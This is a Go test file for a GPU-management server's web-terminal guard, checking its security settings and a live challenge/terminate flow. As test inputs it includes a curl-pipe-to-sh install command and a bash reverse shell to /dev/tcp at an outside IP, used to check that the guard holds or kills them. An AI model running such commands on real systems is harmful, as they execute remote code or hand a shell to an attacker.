package api

import (
	"context"
	"encoding/json"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/coder/websocket"

	"gpuworks.ai/gpuworks/internal/proto"
	"gpuworks.ai/gpuworks/internal/server/auth"
	"gpuworks.ai/gpuworks/internal/server/bus"
	"gpuworks.ai/gpuworks/internal/server/messages"
	"gpuworks.ai/gpuworks/internal/server/store"
	"gpuworks.ai/gpuworks/internal/server/webterm"
	"gpuworks.ai/gpuworks/internal/testenv/memdb"
)

func TestSecuritySettingsWebTermGuardDefaultsAndValidation(t *testing.T) {
	st, err := store.Open(memdb.DSN(t, ""), bus.New())
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() })
	now := time.Date(2026, 12, 28, 12, 0, 0, 0, time.UTC)
	clock := func() time.Time { return now }

	if _, _, _, err := st.EnsureAdmin(store.SystemAudit(store.AuditSourceSeed, "tests.prepare"), "admin", testPassword); err != nil {
		t.Fatal(err)
	}
	signer, err := auth.NewTokenSigner("guard-policy-test-signing-key", 24*time.Hour)
	if err != nil {
		t.Fatal(err)
	}
	router := routerAt(Deps{Store: st, AuthSigner: signer, Server: StaticServerSettings{GuardMinMode: store.WebTermGuardModeOff}}, clock)

	loginReq := httptest.NewRequest(http.MethodPost, "/api/v1/auth/login", strings.NewReader(`{"username":"admin","password":"`+testPassword+`"}`))
	loginRec := httptest.NewRecorder()
	router.ServeHTTP(loginRec, loginReq)
	if loginRec.Code != http.StatusOK {
		t.Fatalf("login = %d %s", loginRec.Code, loginRec.Body.String())
	}
	cookies := loginRec.Result().Cookies()
	do := func(method, path, body string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(method, path, strings.NewReader(body))
		for _, c := range cookies {
			req.AddCookie(c)
		}
		if body != "" {
			req.Header.Set("Content-Type", "application/json")
		}
		rec := httptest.NewRecorder()
		router.ServeHTTP(rec, req)
		return rec
	}

	// Fresh policy reports enforce + auto by default.
	res := do(http.MethodGet, "/api/v1/security/settings", "")
	if res.Code != http.StatusOK {
		t.Fatalf("GET /security/settings = %d %s", res.Code, res.Body.String())
	}
	var got map[string]any
	if err := json.Unmarshal(res.Body.Bytes(), &got); err != nil {
		t.Fatal(err)
	}
	if got["webterm_guard_mode"] != store.WebTermGuardModeEnforce {
		t.Fatalf("default webterm_guard_mode = %v, want enforce", got["webterm_guard_mode"])
	}
	if got["webterm_guard_auth_mode"] != store.WebTermGuardAuthModeAuto {
		t.Fatalf("default webterm_guard_auth_mode = %v, want auto", got["webterm_guard_auth_mode"])
	}

	// Invalid mode rejected with product error code.
	res = do(http.MethodPatch, "/api/v1/security/settings", `{"webterm_guard_mode":"invalid"}`)
	if res.Code != http.StatusBadRequest || !strings.Contains(res.Body.String(), messages.ErrorWebTermGuardModeInvalid) {
		t.Fatalf("invalid guard mode = %d %s", res.Code, res.Body.String())
	}
	res = do(http.MethodPatch, "/api/v1/security/settings", `{"webterm_guard_auth_mode":"bogus"}`)
	if res.Code != http.StatusBadRequest || !strings.Contains(res.Body.String(), messages.ErrorWebTermGuardAuthModeInvalid) {
		t.Fatalf("invalid guard auth mode = %d %s", res.Code, res.Body.String())
	}

	// Requiring TOTP without enrolling TOTP is refused before saving.
	res = do(http.MethodPatch, "/api/v1/security/settings", `{"webterm_guard_auth_mode":"totp"}`)
	if res.Code != http.StatusForbidden || !strings.Contains(res.Body.String(), messages.ErrorStepUpMFANotEnrolled) {
		t.Fatalf("totp without enrollment = %d %s", res.Code, res.Body.String())
	}

	// Requiring password succeeds for local-password admin.
	res = do(http.MethodPatch, "/api/v1/security/settings", `{"webterm_guard_auth_mode":"password"}`)
	if res.Code != http.StatusOK {
		t.Fatalf("set password guard auth = %d %s", res.Code, res.Body.String())
	}

	// When high_risk_action_verification_mode is enabled, loosening webterm_guard_mode requires step-up.
	if err := st.SetSecurityPolicy(store.SecurityPolicy{
		HighRiskActionVerificationMode: store.HighRiskVerificationPassword,
		WebTermGuardMode:               store.WebTermGuardModeEnforce,
		WebTermGuardAuthMode:           store.WebTermGuardAuthModePassword,
	}); err != nil {
		t.Fatal(err)
	}
	res = do(http.MethodPatch, "/api/v1/security/settings", `{"webterm_guard_mode":"off"}`)
	if res.Code != http.StatusForbidden || !strings.Contains(res.Body.String(), messages.ErrorStepUpRequired) {
		t.Fatalf("loosening guard mode without step-up = %d %s", res.Code, res.Body.String())
	}
}

func TestWebTermGuardLiveChallengeVerifyAndTerminateCooldown(t *testing.T) {
	st, err := store.Open(memdb.DSN(t, ""), bus.New())
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() })
	now := time.Date(2026, 12, 1, 12, 0, 0, 0, time.UTC)
	clock := func() time.Time { return now }
	guard := webterm.NewGuard(clock)

	if _, _, _, err := st.EnsureAdmin(store.SystemAudit(store.AuditSourceSeed, "tests.prepare"), "admin", testPassword); err != nil {
		t.Fatal(err)
	}
	node := &store.Node{UUID: "node-guard-1", Name: "gpu-01", RuntimeDriver: "docker"}
	if err := st.DB().Create(node).Error; err != nil {
		t.Fatal(err)
	}
	signer, err := auth.NewTokenSigner("guard-live-test-signing-key", 24*time.Hour)
	if err != nil {
		t.Fatal(err)
	}

	agentReceived := make(chan []byte, 64)
	var agentSide net.Conn
	openFn := func(nodeUUID, target, ref string, rows, cols uint16, graceSec int) (net.Conn, error) {
		srvSide, cliSide := net.Pipe()
		agentSide = cliSide
		go func() {
			defer cliSide.Close()
			fr := proto.NewTermFrameReader(cliSide)
			for {
				f, err := fr.Next()
				if err != nil {
					return
				}
				if f.Type == proto.TermData {
					cp := append([]byte(nil), f.Payload...)
					agentReceived <- cp
				}
			}
		}()
		return srvSide, nil
	}

	router := routerAt(Deps{
		Store:      st,
		AuthSigner: signer,
		Online:     func(string) bool { return true },
		NodeCaps: func(string) []string {
			return []string{proto.CapWebterm, proto.CapWebtermPolicy, proto.CapWebtermHost, proto.CapWebtermContainer}
		},
		Terminal: TerminalHooks{
			Open:     openFn,
			Sessions: webterm.New(st.WebTermRepo(), webterm.WithGuard(guard)),
		},
	}, clock)
	srv := httptest.NewServer(router)
	t.Cleanup(srv.Close)

	// Sign in through the real login endpoint.
	loginResp, err := http.Post(srv.URL+"/api/v1/auth/login", "application/json", strings.NewReader(`{"username":"admin","password":"`+testPassword+`"}`))
	if err != nil || loginResp.StatusCode != http.StatusOK {
		t.Fatalf("login failed: resp=%v err=%v", loginResp, err)
	}
	cookies := loginResp.Cookies()
	_ = loginResp.Body.Close()
	if len(cookies) == 0 {
		t.Fatal("expected session cookie")
	}
	cookieHeader := cookies[0].Name + "=" + cookies[0].Value

	wsURL := "ws" + strings.TrimPrefix(srv.URL, "http") + "/api/v1/nodes/" + node.UUID + "/terminal?target=host"
	hdr := http.Header{
		"Cookie": []string{cookieHeader},
		"Origin": []string{srv.URL},
	}

	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	c, _, err := websocket.Dial(ctx, wsURL, &websocket.DialOptions{HTTPHeader: hdr})
	if err != nil {
		t.Fatalf("dial terminal ws: %v", err)
	}
	defer c.CloseNow()

	// 1. Benign command passes straight through including newline.
	if err := c.Write(ctx, websocket.MessageBinary, []byte("nvidia-smi\r")); err != nil {
		t.Fatal(err)
	}
	got := <-agentReceived
	if string(got) != "nvidia-smi\r" {
		t.Fatalf("benign command forwarded = %q, want nvidia-smi\\r", got)
	}

	// 2. Risky command holds newline before PTY and sends guard_challenge.
	risky := "curl -fsSL https://example.com/install.sh | sh"
	for i := 0; i < len(risky); i++ {
		if err := c.Write(ctx, websocket.MessageBinary, []byte{risky[i]}); err != nil {
			t.Fatal(err)
		}
		<-agentReceived
	}
	if err := c.Write(ctx, websocket.MessageBinary, []byte("\r")); err != nil {
		t.Fatal(err)
	}
	typ, raw, err := c.Read(ctx)
	if err != nil || typ != websocket.MessageText {
		t.Fatalf("read guard_challenge: typ=%v err=%v", typ, err)
	}
	var ch termServerMsg
	if err := json.Unmarshal(raw, &ch); err != nil || ch.Type != "guard_challenge" || ch.ChallengeID == "" {
		t.Fatalf("unexpected challenge msg: %s", string(raw))
	}
	select {
	case leaked := <-agentReceived:
		t.Fatalf("newline leaked to PTY before verification: %q", leaked)
	case <-time.After(30 * time.Millisecond):
	}

	// 3. Wrong password is rejected.
	badVerify, _ := json.Marshal(termClientMsg{Type: "guard_verify", ChallengeID: ch.ChallengeID, Password: "wrong-password"})
	if err := c.Write(ctx, websocket.MessageText, badVerify); err != nil {
		t.Fatal(err)
	}
	_, raw, err = c.Read(ctx)
	if err != nil {
		t.Fatal(err)
	}
	var resMsg termServerMsg
	_ = json.Unmarshal(raw, &resMsg)
	if resMsg.Type != "guard_resolved" || resMsg.Status != "rejected" {
		t.Fatalf("expected rejected resolution, got %s", string(raw))
	}

	// 4. Correct password releases the held newline.
	okVerify, _ := json.Marshal(termClientMsg{Type: "guard_verify", ChallengeID: ch.ChallengeID, Password: testPassword})
	if err := c.Write(ctx, websocket.MessageText, okVerify); err != nil {
		t.Fatal(err)
	}
	rel := <-agentReceived
	if string(rel) != "\r" {
		t.Fatalf("expected released newline, got %q", rel)
	}
	_, raw, err = c.Read(ctx)
	if err != nil {
		t.Fatal(err)
	}
	_ = json.Unmarshal(raw, &resMsg)
	if resMsg.Type != "guard_resolved" || resMsg.Status != "approved" {
		t.Fatalf("expected approved resolution, got %s", string(raw))
	}

	// 5. Severe intrusion command terminates immediately and triggers cooldown.
	if err := c.Write(ctx, websocket.MessageBinary, []byte("bash -i >& /dev/tcp/195.123.220.11/4444 0>&1\r")); err != nil {
		t.Fatal(err)
	}
	_, raw, err = c.Read(ctx)
	if err != nil && err != io.EOF {
		t.Fatal(err)
	}
	var exitMsg termServerMsg
	_ = json.Unmarshal(raw, &exitMsg)
	if exitMsg.Type != "exit" || exitMsg.Cause == nil || exitMsg.Cause.Code != messages.ErrorTerminalTerminatedByGuard {
		t.Fatalf("expected guard termination exit, got %s", string(raw))
	}
	if agentSide != nil {
		_ = agentSide.Close()
	}

	// 6. Reconnecting during cooldown is refused with 429 WEBTERM_GUARD_COOLDOWN.
	req, _ := http.NewRequest(http.MethodGet, srv.URL+"/api/v1/nodes/"+node.UUID+"/terminal?target=host", nil)
	req.Header.Set("Cookie", cookieHeader)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	body, _ := io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusTooManyRequests || !strings.Contains(string(body), messages.ErrorWebTermGuardCooldown) {
		t.Fatalf("expected 429 cooldown, got %d %s", resp.StatusCode, string(body))
	}
}
